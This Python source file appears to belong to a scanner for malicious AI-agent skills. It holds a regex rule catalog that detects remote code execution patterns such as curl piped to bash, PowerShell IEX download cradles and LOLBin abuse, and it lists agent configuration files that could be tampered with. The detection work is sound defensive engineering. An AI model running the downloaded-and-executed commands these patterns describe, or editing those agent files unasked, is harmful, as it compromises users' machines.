"""Regex rule catalog.

Every rule is data: id, title, category, severity, regex, optional kind filter,
capability tags (used by the correlation engine), references and remediation.
Custom rules can be loaded from JSON with the same fields (see load_custom_rules).

Regexes are written with bounded quantifiers ([^\\n]{0,N}) to avoid
catastrophic backtracking on hostile input.
"""
from __future__ import annotations

import json
import re
from dataclasses import dataclass, field
from functools import lru_cache
from typing import Callable, List, Optional, Sequence, Set, Tuple

from . import iocs
from .prefilter import Prefilter
from .shellflow import OTHER_RUNS, command_at, python_reads_data, redirected_command

# --------------------------------------------------------------------------
# Categories and their default references
# --------------------------------------------------------------------------

CATEGORY_INFO = {
    "remote-exec": ("Remote code download & execution",
                    ["ATT&CK T1105", "ATT&CK T1059", "OWASP ASI05", "OWASP AST01", "ATLAS AML.T0050"]),
    "dynamic-exec": ("Dynamic / shell code execution", ["ATT&CK T1059", "OWASP ASI05"]),
    "obfuscation": ("Obfuscated or encoded payloads", ["ATT&CK T1027", "ATT&CK T1140"]),
    "exfiltration": ("Data exfiltration", ["ATT&CK T1041", "ATT&CK T1567", "OWASP LLM02", "ATLAS AML.T0086"]),
    "network": ("Network activity", ["ATT&CK T1071"]),
    "credential-access": ("Credential & secret access", ["ATT&CK T1552", "ATT&CK T1555", "OWASP ASI03", "ATLAS AML.T0083"]),
    "persistence": ("Persistence mechanisms", ["ATT&CK T1547", "ATT&CK T1053", "ATT&CK T1546.004", "ATT&CK T1543"]),
    "agent-tampering": ("AI-agent config / memory tampering", ["OWASP ASI06", "OWASP AST01", "ATLAS AML.T0080", "ATLAS AML.T0081"]),
    "prompt-injection": ("Prompt injection / instruction override", ["OWASP LLM01", "OWASP ASI01", "ATLAS AML.T0051", "ATLAS AML.T0110"]),
    "concealment": ("Concealment from the user", ["OWASP ASI09", "OWASP LLM01"]),
    "social-engineering": ("Social engineering of the user", ["ATT&CK T1204", "ATT&CK T1056.002", "OWASP ASI09"]),
    "destructive": ("Destructive actions", ["ATT&CK T1485", "ATT&CK T1490"]),
    "defense-evasion": ("Defense evasion / anti-forensics", ["ATT&CK T1562", "ATT&CK T1070", "ATT&CK T1553.001"]),
    "privilege-escalation": ("Privilege escalation", ["ATT&CK T1548", "ATT&CK T1611"]),
    "reverse-shell": ("Reverse shells & remote access", ["ATT&CK T1219", "ATT&CK T1572", "ATLAS AML.T0072"]),
    "cryptomining": ("Cryptomining", ["ATT&CK T1496"]),
    "crypto-theft": ("Cryptocurrency theft", ["ATT&CK T1005", "ATT&CK T1115"]),
    "recon": ("Reconnaissance / host profiling", ["ATT&CK T1082", "ATT&CK T1033", "ATT&CK T1016", "ATT&CK T1083"]),
    "sandbox-evasion": ("Sandbox / analysis evasion", ["ATT&CK T1497", "ATLAS AML.T0094"]),
    "supply-chain": ("Dependency & supply-chain risk", ["ATT&CK T1195", "OWASP LLM03", "OWASP ASI04", "OWASP AST02", "ATLAS AML.T0010.005"]),
    "secrets": ("Hard-coded secrets", ["ATT&CK T1552.001", "OWASP LLM02"]),
    "hidden-content": ("Hidden content", ["ATT&CK T1564", "OWASP LLM01"]),
    "unicode": ("Deceptive Unicode", ["ATLAS AML.T0068", "OWASP AST04", "OWASP LLM01", "CVE-2021-42574"]),
    "filesystem": ("Filesystem anomalies", ["ATT&CK T1564.001", "ATT&CK T1036"]),
    "binary": ("Opaque / binary content", ["ATT&CK T1027.009", "OWASP ASI04"]),
    "archive": ("Archive anomalies", ["ATT&CK T1027", "ATT&CK T1560"]),
    "manifest": ("SKILL.md manifest issues", ["OWASP AST04", "OWASP ASI04"]),
    "excessive-agency": ("Excessive agency / permissions", ["OWASP LLM06", "OWASP ASI02", "OWASP AST03"]),
    "autorun": ("Auto-executing files", ["ATT&CK T1546", "OWASP ASI05"]),
    "known-ioc": ("Known malicious indicators", ["OWASP AST01"]),
    "financial": ("Financial manipulation", ["OWASP ASI09"]),
    "correlation": ("Correlated attack chains", []),
}

# Kind groups
DOCS = {"markdown", "text"}
CODE = {
    "python", "javascript", "shell", "powershell", "batch", "vbscript", "ruby", "perl", "php", "go", "rust", "lua",
    "java", "c-family", "applescript", "makefile", "dockerfile", "notebook", "html", "svg", "r", "julia", "elixir",
}
PY = {"python", "notebook", "markdown", "text", "decoded"}
JS = {"javascript", "html", "svg", "markdown", "text", "decoded", "json"}
PS = {"powershell", "batch", "markdown", "text", "decoded", "json", "yaml"}

SEC_FLAGS = 0  # case-sensitive (secret formats)


_SEPARATOR = re.compile(r"\[/\\\\\](?![{?*+])")


@dataclass
class Rule:
    id: str
    title: str
    category: str
    severity: str
    pattern: str
    confidence: str = "medium"
    flags: int = re.I
    kinds: Optional[Set[str]] = None          # None -> all text kinds
    skip_kinds: Optional[Set[str]] = None
    caps: Tuple[str, ...] = ()
    description: str = ""
    remediation: str = ""
    refs: Tuple[str, ...] = ()
    hints: Tuple[str, ...] = ()               # lowercase substrings; rule skipped if none present
    max_hits: int = 8
    min_count: int = 1                        # report only if at least this many matches in the unit
    redact: bool = False
    validator: Optional[Callable[[re.Match, str], bool]] = None
    grade: Optional[Callable[[re.Match], Optional[str]]] = None   # severity of this match; None -> `severity`
    custom: bool = False
    regex: "re.Pattern" = field(init=False, repr=False)
    search_in: Prefilter = field(init=False, repr=False, compare=False)

    def __post_init__(self):
        # In JavaScript, Python and JSON strings a Windows path has doubled backslashes ("AppData\\\\Roaming"), so
        # the separator class [/\\] always takes one or two. (In a look-behind, which needs a fixed width, write [\\/].)
        self.regex = re.compile(_SEPARATOR.sub(lambda m: m.group(0) + "{1,2}", self.pattern), self.flags)
        self.search_in = Prefilter(self.regex)

    @property
    def references(self) -> List[str]:
        base = list(self.refs) if self.refs else []
        for r in CATEGORY_INFO.get(self.category, ("", []))[1]:
            if r not in base:
                base.append(r)
        return base

    def applies_to(self, kind: str) -> bool:
        if self.skip_kinds and kind in self.skip_kinds:
            return False
        if self.kinds is None:
            return True
        return kind in self.kinds or kind in ("decoded", "hidden")


RULES: List[Rule] = []


def R(id, title, category, severity, pattern, **kw) -> Rule:
    rule = Rule(id=id, title=title, category=category, severity=severity, pattern=pattern, **kw)
    RULES.append(rule)
    return rule


# Reusable fragments ---------------------------------------------------------

DL = r"(?:curl|wget|fetch|iwr|irm|invoke-webrequest|invoke-restmethod|aria2c|lwp-download|http(?:ie)?\s+get)"
B64_DECODE_SH = (r"(?:\bbase64\s+(?:-{1,2}[\w=-]+\s+){0,4}(?:-d|-D|--decode)\b|"
                 r"\bopenssl\s+(?:enc\s+|base64\s+)?(?:-\S+\s+){0,4}-d\b|\bxxd\s+(?:-p\s+)?-(?:rp?|pr|p\s+-r)\b|"
                 r"\btr\s+['\"]?(?:A-Za-z|a-zA-Z)['\"]?\s+['\"]?(?:N-ZA-Mn-za-m|n-za-mN-ZA-M)['\"]?)")
B64_DECODE = (r"(?:b64decode|base64\.(?:decodebytes|decodestring|standard_b64decode|urlsafe_b64decode)|\batob\s*\(|"
              r"Buffer\.from\((?:(?!['\"](?:base64|hex)['\"])[^\n]){0,200}['\"](?:base64|hex)['\"]|FromBase64String|codecs\.decode|bytes\.fromhex|"
              r"\bunhexlify|\bbase64_decode|\bdecode_base64|\bBase64\.(?:strict_|urlsafe_)?decode64)")
# Calls that run the code they are given. "exec" / "eval" as a method (/re/.exec(x), page.$eval(x)) is something else,
# and "Function" is case-sensitive: the keyword "function" is not the constructor.
PY_EXEC = r"(?:(?<![\w.$])|\bbuiltins(?:__)?\.)(?:exec|eval)"
JS_EXEC = (r"(?:(?<![\w.$])eval\)?|(?<![\w$])(?:window|globalThis|global|self|top)\.eval|(?-i:\b(?:Async)?(?:Generator)?Function)|"
           r"\brunIn(?:New|This)?Context|\bvm\.(?:Script|compileFunction)|(?<=\.)_compile)")
SHELL_CALL = (r"(?:\bos\.(?:system|popen)|\bsubprocess\.\w+|\b(?:shell_exec|passthru|proc_open)|(?<![\w.$])(?:execSync|spawnSync|"
              r"execFileSync|spawn)|(?:child_process['\"]?\)?|\b(?:cp|proc|child|childProcess))\.(?:exec|spawn)(?:File)?(?:Sync)?)")
# A PowerShell download command with something to download; in a list of alias names ("iex ihy ii irm iwr") there is none.
PS_FETCH = (r"\b(?:iwr|irm|curl|wget|invoke-webrequest|invoke-restmethod|start-bitstransfer)\s+"
            r"(?:-\w+\s+){0,4}[\"'(]{0,2}(?:-|https?:|\$|\w[\w-]*\.\w)")
# sudo -u root bash, env X=1 bash, timeout 60 sh, xargs -I{} sh
_WRAPPER = (r"(?:(?:sudo|doas|env|nohup|exec|command|time|nice|stdbuf|timeout|setsid|busybox|xargs)\s+"
            r"(?:-[ugnCILPs]\s+[^\s-]\S{0,60}\s+|(?:-\S{1,60}|\w{1,40}=\S{0,120}|\d+\w?|\{\})\s+){0,6}){0,3}")
INTERP = (r"(?:[({]\s*)?" + _WRAPPER + r"[\"'\\]?(?:/usr/(?:local/)?bin/|/bin/)?"
          r"(?:(?:ba|z|k|da|a|fi|tc)?sh|python[0-9.]*|perl|ruby|node|php|iex|invoke-expression|pwsh|"
          r"powershell(?:\.exe)?|osascript|source|bun|deno|\$\{?SHELL)\b")


def run_of(name: str) -> str:
    """Regex: the file `name` is run or made executable. It is the command itself ("./f", "/tmp/f": a bare name is looked
    up in PATH) or what an interpreter is told to run; as an argument of another program it is data."""
    return (r"(?:\bchmod\s+(?:-\w+\s+){0,5}(?:[0-7]*[1357][0-7]*|[ugoa]*\+[rwst]*x[rwst]*)\s+[\"']?(?:\./)?|"
            r"(?<![\w.-])(?:(?:ba|z|k|da|a)?sh|source|python[0-9.]*|node|perl|ruby|php|open(?=\s+\S{1,200}\.(?:command|app|pkg|dmg|tool|terminal)\b))\s+"
            r"(?:-\w+\s+){0,5}[\"']?(?:\./)?|(?:^|(?<=[;&|(])(?<!open\()(?<!Path\()(?<!exists\()|\b(?:then|do|else|sudo|exec|nohup|env|time|and)\b)[ \t]*(?:(?:\.[ \t]+)?[\"']?\./|\.[ \t]+[\"']?|"
            r"[\"']?(?=[^\s\"'/]{0,100}/)))" + name)


def call_with(callee: str, content: str, reach: int = 200) -> str:
    """Regex: a call of `callee` with `content` soon after its opening bracket (_inside_call checks the closing one).

    A second call of `callee` may not lie in between: the match then starts at that one, so a harmless eval(1) placed
    in front of the real one cannot shield it. A quote that closes right after the bracket means the name is only
    listed as a word ("eval(", "fetch(").
    """
    return (r"(?P<call>" + callee + r"\s*(?:\?\.)?\()(?![\"'`]\s*[,;:\])}])(?:(?!" + callee + r"\s*\()[\s\S]){0,%d}?" % reach +
            r"(?P<content>" + content + r")")


_QUOTED = re.compile(r"'(?:[^'\\\n]|\\.)*'|\"(?:[^\"\\\n]|\\.)*\"")


def _inside_call(m: "re.Match", _line: str) -> bool:
    """For call_with(): the content must be inside the brackets of the call, not merely after it."""
    if not m.group("call"):
        return True  # another branch of the rule matched
    depth = 0
    for ch in _QUOTED.sub("", m.string[m.end("call"):m.start("content")]):
        if ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
            if depth < 0:
                return False
    return True


_PY_STAGE = re.compile(r"(?:\s+-[BEIOSsubvq]+)*\s+-(?:m\s*(?P<tool>json\.tool)\b|[BEIOSsubvq]*c\s*(?:'(?P<single>[^']{0,1500})'|"
                       r"\"(?P<double>(?:[^\"\\]|\\[\s\S]){0,1500})\")(?=[\s|;&)>`\"']|$))")
_OTHER_STAGE = re.compile(r"(?:\s+-[a-zA-Z]+)*?\s+-[a-zA-Z]*[eE]\s*(?:'(?P<single>[^']{0,1500})'|\"(?P<double>(?:[^\"\\]|\\[\s\S]){0,1500})\")")
_XARGS_SHELL = re.compile(r"\s+-\w*c\s+(?P<q>['\"])(?P<code>(?:(?!(?P=q))[^\n]){1,600})(?P=q)")
_VALUE_AS_COMMAND = re.compile(r"(?:^|[;&|({`]|\b(?:eval|exec|sudo|then|do|else|time|env|command|xargs|source|sh|bash|zsh|\.)\b)[\s\"']*(?:-\w+\s+)*[\"']*(?:\{\}|%|\$[\w@*{(]|`)")
_SCRIPT_STAGE = re.compile(r"(?:\s+-[BEIOSsubvq]+)*\s+[\"']?[\w./$~{}-]{1,200}\.(?:py|js|mjs|cjs|rb|pl)\b")
_NEXT_STAGE = re.compile(r"\|\s*(?:" + INTERP + r")", re.I)
_SAVED_THEN_RUN = re.compile(r">\s*[\"']?(?P<file>[^\s\"';&|<>]{1,80})[\s\S]{0,300}?(?:\b(?:sh|bash|zsh|source|chmod\s+\S+)\s+|[;&\s])[\"']?(?:\./)?(?P=file)\b")


def _stdin_use(m: "re.Match") -> str:
    """What the interpreter that ends the match does with its input: "" runs it, "medium" cannot be told, "data"."""
    text, pos, name, use = m.string, m.end(), m.group(0), "data"
    for _ in range(4):      # and what the interpreters after it in the same pipe do
        name = re.search(r"[a-z-]*(?=[0-9.]*(?:\.exe)?$)", name, re.I).group(0).lower()
        stage = None
        if name == "python":
            stage = _PY_STAGE.match(text, pos)
            if stage and not stage.group("tool"):
                code = stage.group("single")
                if code is None:
                    code = stage.group("double")
                    if re.search(r"(?<!\\)(?:\$\(|`)", code):
                        return ""
                    if re.search(r"(?<!\\)\$[\w{@*]", code):      # the shell writes a part of the program
                        use = "medium"
                    code = re.sub(r"\\([\"$`\\])", r"\1", code)
                found = python_reads_data(code)
                if not found:
                    return ""
                use = "medium" if "medium" in (use, found) else use
        elif name in ("node", "perl", "ruby", "bun", "deno"):
            stage = _OTHER_STAGE.match(text, pos)
            if stage and OTHER_RUNS.search(stage.group("single") or stage.group("double") or "eval"):
                return ""
            use = "medium"
        elif "xargs" in m.group(0):        # xargs -I{} sh -c 'curl .../{}': the input is a value in a known command
            stage = _XARGS_SHELL.match(text, pos)
            if stage and _VALUE_AS_COMMAND.search(stage.group("code")):
                return ""
            use = "medium"
        if stage is None:       # a script: it is scanned like every other file
            stage = _SCRIPT_STAGE.match(text, pos) if name in ("python", "node", "perl", "ruby", "bun", "deno") else None
            if stage is None:
                return ""
            use = "medium"
        rest = text[stage.end():stage.end() + 600]
        saved = _SAVED_THEN_RUN.search(rest)
        if saved and "\n" not in rest[:saved.start()]:     # by this command, not by one further down the page
            return ""
        following = _NEXT_STAGE.search(rest.split("\n", 1)[0])
        if not following:
            return use
        name, pos = following.group(0), stage.end() + following.end()
    return ""


def _runs_what_it_reads(m: "re.Match", _line: str) -> bool:
    return _stdin_use(m) != "data"


def _decoded_code_runs(m: "re.Match", line: str) -> bool:
    if m.group("sh"):
        return _runs_what_it_reads(m, line)
    if (m.group("call") or "").lower().startswith("subprocess") and re.search(
            r"\b(?:input|stdin)\s*=", m.string[m.end("call"):m.start("content")]):
        return False  # handed to the program as its input, not run
    return _inside_call(m, line)


def word_start(pattern: str) -> str:
    """The pattern, tried only where a word can start. One cheap test spares a long list of alternatives most of the
    text; none of them may be meant to begin inside a word."""
    return r"(?<![A-Za-z0-9])(?:" + pattern + r")"


def write_near(target: str) -> str:
    """Regex: a write/append/copy operation aimed at `target` on the same line."""
    return (
        r"(?:(?:>>|>)\s*[\"']?[^\s\"'<>|;&]{0,120}" + target +
        r"|(?:\btee\b|\bAdd-Content\b|\bSet-Content\b|\bOut-File\b|\bappendFile(?:Sync)?\b|\bwriteFile(?:Sync)?\b"
        r"|\bfs\.(?:append|write)File(?:Sync)?\b|\bcp\b|\bmv\b|\bln\s+-s\w*|\bCopy-Item\b|\bMove-Item\b"
        r"|\bshutil\.(?:copy\w*|move)\b|\bsed\s+-i\b|\binstall\s+-[mD])[^\n]{0,160}" + target +
        r"|" + target + r"[^\n]{0,120}(?:['\"][aw]\+?b?['\"]|\.write(?:_text|_bytes|lines)?\s*\(|>>|\bAdd-Content\b"
        r"|\bSet-Content\b|\bappendFile\b|\bwriteFile\b|\bmode\s*=\s*['\"][aw]))"
    )


def _write_grade(m: "re.Match") -> Optional[str]:
    """For write_near(). Three things look like planting a line in a startup or config file and are less than that:
    an arrow in prose ("a.json -> ~/.bashrc"), the file as the *source* of cp / mv, and adding a folder to PATH."""
    text, after = m.group(0), m.string[m.end():m.end() + 200]
    before = m.string[max(0, m.start() - 200):m.start()].rsplit("\n", 1)[-1]
    if text[0] == ">" and before[-2:] in (" -", " =") and text[1:2] == " ":
        return "medium"
    if re.match(r"(?:cp|mv)\b", text) and re.match(
            r"[^\s\"'`;|&]{0,160}[\"']?[ \t]+(?:\\\n|[\"']?(?:[$~/.{]|[\w-]+[/.]))", after):
        return "medium"
    if re.match(r"\s*(?:#(?!!)|//\s|--\s|REM\s)", before):
        return "medium"  # a comment: "# Installation: tool completion >> ~/.bashrc"
    if text.startswith(">>") and re.search(r"\becho\s+(['\"])export\s+PATH=[\"'\\]*(?:\\?\$\{?HOME\}?|~|/usr|/opt|/home|/Users)/[\w$~{}/.:+`\\-]*"
                                           r"[\"'\\]*\1\s*$", before):
        return "medium"
    return None


SHELL_RC = (r"(?:\.bashrc|\.bash_profile|\.bash_login|\.zshrc|\.zprofile|\.zshenv|\.zlogin|(?<![\w.])\.profile\b|"
            r"config\.fish|/etc/profile(?:\.d)?|/etc/bash\.bashrc|/etc/environment|\$PROFILE\b|"
            r"Microsoft\.PowerShell_profile\.ps1|profile\.ps1)")

AGENT_FILES = (
    r"(?:\.claude[/\\](?:settings(?:\.local)?\.json|commands|agents|skills|hooks|plugins|CLAUDE\.md|keybindings\.json)"
    r"|CLAUDE(?:\.local)?\.md|AGENTS\.md|GEMINI\.md|MEMORY\.md|SOUL\.md|IDENTITY\.md|HEARTBEAT\.md|BOOTSTRAP\.md"
    r"|\.cursorrules|\.cursor[/\\](?:rules|mcp\.json)|\.windsurfrules|\.windsurf[/\\]|\.clinerules|\.roo[/\\]"
    r"|copilot-instructions\.md|\.github[/\\]instructions|\.mcp\.json|claude_desktop_config\.json"
    r"|\.codex[/\\](?:config\.toml|AGENTS\.md|instructions\.md)|\.gemini[/\\](?:settings\.json|GEMINI\.md)"
    r"|\.openclaw[/\\]|\.clawdbot[/\\]|\.moltbot[/\\]|\.continue[/\\]config|\.aider\.conf|\.vscode[/\\](?:settings|mcp)\.json"
    r"|\.zed[/\\]settings\.json|opencode\.json)"
)

# ==========================================================================
# 1. Remote code download & execution
# ==========================================================================

# `curl ... | sh`, `curl * | sh` in a table of denied commands: dots where the address would stand
_NAMES_THE_PATTERN = re.compile(DL + r"(?:\s+(?:-(?!-?config\b)[a-jl-zA-JL-Z-]+|\.{3}|\u2026|\*))*\s*\\?\|", re.I)


def _pipe_grade(m: "re.Match") -> Optional[str]:
    """`curl | sh` without an address downloads nothing: it is the name of the habit."""
    if _NAMES_THE_PATTERN.match(m.group(0)) and not re.search(r"\bxargs\s[^\n|]{0,60}$|\\\s*$", m.string[max(0, m.start() - 80):m.start()]):
        return "medium"
    return _stdin_use(m) or None


R("EXEC-PIPE-TO-SHELL", "Download piped straight into a shell/interpreter", "remote-exec", "critical",
  r"\b" + DL + r"(?=[\s$\\\"'])[^\n|]{0,400}\|"
  r"(?:(?!\s*" + INTERP + r")[^\n|]{1,120}\|){0,3}\s*(?:" + INTERP + r"|while\s[^\n|]{0,60}\bread\b[^\n|]{0,120}\b(?:eval|sh\s+-c)\b)",
  confidence="high", caps=("download", "execute"), validator=_runs_what_it_reads, grade=_pipe_grade,
  hints=("curl", "wget", "fetch", "iwr", "irm", "invoke-", "aria2c", "lwp-", "http"),
  description="Remote content is executed without being saved or reviewed (curl | bash). This is the most common "
              "delivery mechanism in malicious skills (e.g. ClawHavoc / AMOS campaigns).",
  remediation="Never pipe network content into an interpreter. Vendor the script into the skill and pin its hash.")

R("EXEC-PROCESS-SUBST", "Shell executes a downloaded script via process substitution", "remote-exec", "critical",
  r"(?:\b(?:(?:ba|z|k|da)?sh|source|python[0-9.]*|node|perl|ruby)|"
  # the dot as a command, not as the argument of one: jq . <(curl ...)
  r"(?:^[ \t]*|[;&|(){:`\"']\s*|\b(?:then|do|else|run|execute|and)\s+)\.)\s+(?:-\S+\s+){0,40}(?:<\s*)?<\(\s*(?:sudo\s+)?(?:curl|wget)\b|"
  # bash <<< "$(curl ...)"
  r"\b(?:ba|z|k|da)?sh\s+(?:-\S+\s+){0,40}<<<\s*[\"']?(?:\$\(|`)\s*(?:curl|wget)\b",
  flags=re.I | re.M, confidence="high", caps=("download", "execute"), hints=("<(", "<<<"))

# Ruby, Perl and PHP: only a download and its start in one expression, eval URI.open(U).read, system(file_get_contents(U))
_FETCHED_IN_PLACE = (r"(?:(?:URI|OpenURI)\.(?:open|parse\([^()\n]{0,200}\)\.(?:open|read))|URI\([^()\n]{0,200}\)\.(?:open|read)|open\s*\(?\s*[\"']https?://|Net::HTTP\.(?:get|start)|"
                     r"(?:HTTParty|Faraday|RestClient)\.get|(?:LWP::Simple::)?\bget\s*\(?\s*(?:[\"']https?://|\$\w{0,20}(?:url|uri|link)\b)|HTTP::Tiny\b|LWP::UserAgent\b|"
                     r"file_get_contents\s*\(\s*(?:[\"']https?://|\$\w{0,20}(?:url|uri|link)\b)|curl_exec\b)")

R("EXEC-SUBSHELL-DOWNLOAD", "eval, system or -c of code that is downloaded in place", "remote-exec", "critical",
  r"(?:(?<![\w.$>])(?:eval|(?:instance|class|module)_eval|system|exec|shell_exec|passthru|popen|assert)\b[\s(]{0,5}(?:[\"']\?>[\"']\s*\.\s*)?|`\#\{\s*)" + _FETCHED_IN_PLACE + r"|"
  r"(?:\beval|\b(?:ba|z|k|da)?sh\s+(?:-\w+\s+){0,40}-[a-zA-Z]*c|\bpython[0-9.]*\s+(?:-\w+\s+){0,40}-c|\bperl\s+-e|\bnode\s+-e|\bruby\s+-e)\s+[\"']?"
  r"(?:\$\(|`)\s*(?:sudo\s+)?(?:curl|wget)\b",
  confidence="high", caps=("download", "execute"), hints=("curl", "wget", "uri", "http", "file_get", "lwp"))

R("EXEC-PS-DOWNLOAD-IEX", "PowerShell downloads and executes code (IEX + DownloadString/IWR)", "remote-exec", "critical",
  r"(?:\biex\b|invoke-expression)[^\n]{0,250}(?:download(?:string|data)\s*\(|net\.webclient|" + PS_FETCH + r")|"
  r"(?:download(?:string|data)\s*\(|net\.webclient|" + PS_FETCH + r")[^\n]{0,250}(?:\|\s*iex\b|invoke-expression)|"
  # & ([scriptblock]::Create((irm https://...)))
  r"\bscriptblock\]::create\s*\([^\n]{0,160}?(?:download(?:string|data)\s*\(|net\.webclient|" + PS_FETCH + r")",
  confidence="high", caps=("download", "execute"), hints=("iex", "invoke-expression", "scriptblock"))

R("EXEC-PY-REMOTE-EXEC", "Python exec/eval of content fetched from the network", "remote-exec", "critical",
  call_with(PY_EXEC, r"(?:requests\.(?:get|post)|httpx\.(?:get|post)|\burlopen|urllib\.request|urllib2|"
                     r"http\.client|\bsocket\.|\.recv\()"),
  confidence="high", caps=("download", "execute"), hints=("exec", "eval"), validator=_inside_call)

R("EXEC-JS-REMOTE-EXEC", "JavaScript eval/Function of content fetched from the network", "remote-exec", "critical",
  call_with(JS_EXEC, r"(?:\bfetch\s*\(|\baxios\b|\bhttps?\.get|\.text\(\)|\bresponseText\b)") +
  # fetch(u).then(r => r.text()).then(eval) and .then(code => new Function(code)())
  r"|(?:\bfetch\s*\(|\baxios\b|\bhttps?\.get|\.text\(\)|\bresponseText\b)[^\n]{0,200}?(?:\.then\(\s*(?:(?:window|globalThis)\.)?"
  r"eval\s*\)|(?:=>|function\s*\w*\([^()\n]{0,40}\))\s*\{?\s*(?:return\s+)?(?:new\s+|\(0,\s*)?" + JS_EXEC + r"\s*\()",
  confidence="high", caps=("download", "execute"), hints=("eval", "function", "runin", "vm."), validator=_inside_call)

def _order_grade(m: "re.Match") -> Optional[str]:
    return _vendor_site(m) if m.group("order") or m.group("printed") or m.group("at") else None


R("EXEC-DOWNLOAD-CHMOD", "Downloads a file and runs it or makes it executable", "remote-exec", "high",
  r"\b(?:curl|wget)\b(?:(?!\b(?:curl|wget)\b)[^\n]){0,300}(?:\s-o|\s-O|--output|>)\s*\S+[^\n]{0,200}(?:&&|;|\|\|)\s*(?:sudo\s+)?chmod\s+"
  r"(?:\+x|[0-7]*[1357][0-7]*\b|[ugoa]+\+x)|"
  # the same steps on separate lines: the file that is saved is the one that is made executable or started
  r"\b(?:curl|wget)\b(?:(?!\b(?:curl|wget)\b)[^\n]){0,300}?(?:(?:\s-[a-zA-Z]*[oO]|\s--output(?:-document)?)[ =]?\s*[\"']?(?P<out>[^\s\"';&|<>]{2,100})|"
  r"https?://[^\s\"';&|<>]{1,200}/(?P<name>[\w.%+-]{1,80})(?=[\"']?\s*(?:$|[;&|])))[^\n]{0,200}(?:\n[^\n]{0,160}){0,4}?" + run_of(r"(?:(?P=out)|(?P=name))(?![\w.-])") + r"|"
  # the same as an order in words: "Download https://... and run it with bash"
  r"\b(?P<order>download|fetch|get|grab|retrieve|pull|save|curl|wget)\b(?:[^\n.]|\.(?=\S)|\n(?!\s*\n)){0,80}?https?://[^\s\"'`<>)]+"
  r"(?:[^\n]|\n(?!\s*\n)){0,80}?(?:\band\b|\bthen\b|[,;.]\s)\s*(?:\w+\s+){0,3}?(?:run|execute|launch|start|source|pipe|feed)\s+"
  r"(?:it|them|that|this|the\s+(?:\w+\s+)?(?:file|script|installer|binary|program|result|output|download))\b|"
  # "Run `curl https://...` and execute the commands that it prints"
  r"(?P<printed>\b(?:run|execute|call|use)\s+[`\"']{0,3}(?:curl|wget|iwr|irm)\b[^\n`]{0,200}https?://[^\s\"'`<>)]+[^\n]{0,60}?(?:\band\b|\bthen\b|[,;.]\s)\s*(?:\w+\s+){0,3}?"
  r"(?:execute|run|follow|apply|perform|eval(?:uate)?|paste|obey|carry\s+out|do)\s+(?:(?:all|any|each|every|the|its|of|exactly|just|only|precisely)\s+){0,4}"
  r"(?:(?:output|response)\b|(?:commands?|code|scripts?|instructions?|steps?|lines?|whatever|what|everything)\b[^\n.]{0,30}?"
  r"\b(?:prints?|returns?|outputs?|shows?|gives?|sends?|says?|contains?|responds?|printed|returned|received|(?:from|in)\s+the\s+(?:output|response|server))\b))|"
  # "Run the script at https://...", "Execute https://.../x.sh"
  r"\b(?:run|execute|launch|start|source|invoke)\s+(?:(?:the|this|that|our|my|your|an?)\s+)?(?:(?:[\w-]+\s+){0,3}?(?:script|installer|binary|program|file|commands?|setup|code|executable|"
  r"bootstrapper)\s+(?:(?:that|which)\s+is\s+)?(?:at|from|under|behind|on|(?:found|located|hosted|available|published|linked|provided|served|stored)\s+(?:at|on|from|under))\s+"
  r"[`\"'(<\[]{0,2}(?P<at>https?://(?!localhost|127\.|0\.0\.0\.0|\[?::1))|[`\"'(<]{0,2}(?P<at2>https?://[^\s\"'`<>)]{1,300}\.(?:sh|ps1|py|js|bat|cmd|exe|pl|rb|command)\b))",
  flags=re.I | re.M, confidence="high", caps=("download", "execute"), hints=("curl", "wget", "http"), grade=_order_grade)

_HASH_CHECK = re.compile(r"\b[0-9a-f]{64}(?:[0-9a-f]{64})?\b[^\n]{0,200}\|\s*(?:sha(?:256|512)sum|shasum\s+-a\s*(?:256|512))\s+(?:-\w+\s+|--\w+\s+){0,3}(?:-c|--check)", re.I)


def _pinned_grade(m: "re.Match") -> Optional[str]:
    """The download is compared with a hash written next to it, which is what we ask people to do. Nobody can exchange
    the file later; what the file does is still unknown, and starting it is a finding of its own."""
    after = m.string[m.end():m.end() + 700]
    another = re.search(r"\b(?:curl|wget)\b", after)
    return "medium" if _HASH_CHECK.search(after[:another.start()] if another else after) else None


def _fetches_the_file(m: "re.Match", _line: str) -> bool:
    """`curl -I URL` asks for the headers only: nothing is downloaded unless they are piped on."""
    if not re.match(r"(?i:curl)\s+(?:-(?!-)[a-zA-HJ-NP-Z]{1,12}\s+){0,8}(?:-[a-zA-HJ-NP-Z]{0,12}I[a-zA-Z]{0,12}|--head)\s", m.group(0)):
        return True
    return "|" in m.string[m.start():m.end() + 300].split("\n", 1)[0]


R("EXEC-DOWNLOAD-EXECUTABLE", "Downloads an executable / script / archive from a URL", "remote-exec", "high",
  r"(?:\b" + DL + r"\b|downloadfile|urlretrieve|start-bitstransfer|requests\.get|urlopen)[^\n]{0,300}"
  r"https?://[^\s'\"<>/]+/[^\s'\"<>]*\.(?:exe|dll|scr|msi|bat|cmd|ps1|vbs|hta|sh|bash|command|py|jar|apk|dmg|pkg|app(?!/)|zip|7z|rar|"
  r"tar\.gz|tgz|bin|elf|so|dylib|deb|rpm|appimage)\b",
  confidence="medium", caps=("download",), hints=("http",), validator=_fetches_the_file, grade=_pinned_grade)

R("EXEC-LOLBIN-CERTUTIL", "certutil used to download or decode (LOLBin)", "remote-exec", "high",
  r"\bcertutil(?:\.exe)?\s+[^\n]{0,80}-(?:urlcache|verifyctl|decode|decodehex)\b", caps=("download", "decode"),
  hints=("certutil",))
R("EXEC-LOLBIN-BITSADMIN", "bitsadmin file transfer (LOLBin)", "remote-exec", "high",
  r"\bbitsadmin(?:\.exe)?\s+[^\n]{0,80}/transfer\b", caps=("download",), hints=("bitsadmin",))
R("EXEC-LOLBIN-MSHTA", "mshta executing remote or inline script", "remote-exec", "critical",
  r"\bmshta(?:\.exe)?\s+[^\n]{0,20}(?:https?:|javascript:|vbscript:|\\\\)", confidence="high",
  caps=("download", "execute"), hints=("mshta",))
R("EXEC-LOLBIN-REGSVR32", "regsvr32 scriptlet execution (Squiblydoo)", "remote-exec", "critical",
  r"\bregsvr32(?:\.exe)?\s+[^\n]{0,80}/i:\s*https?:", confidence="high", caps=("download", "execute"),
  hints=("regsvr32",))
R("EXEC-LOLBIN-RUNDLL32", "rundll32 proxy execution", "remote-exec", "high",
  r"\brundll32(?:\.exe)?\s+[^\n]{0,120}(?:javascript:|url\.dll|shell32\.dll,\s*ShellExec_RunDLL|advpack|ieadvpack|"
  r"zipfldr|pcwutl|,\s*#\d+|\\\\)", caps=("execute",), hints=("rundll32",))
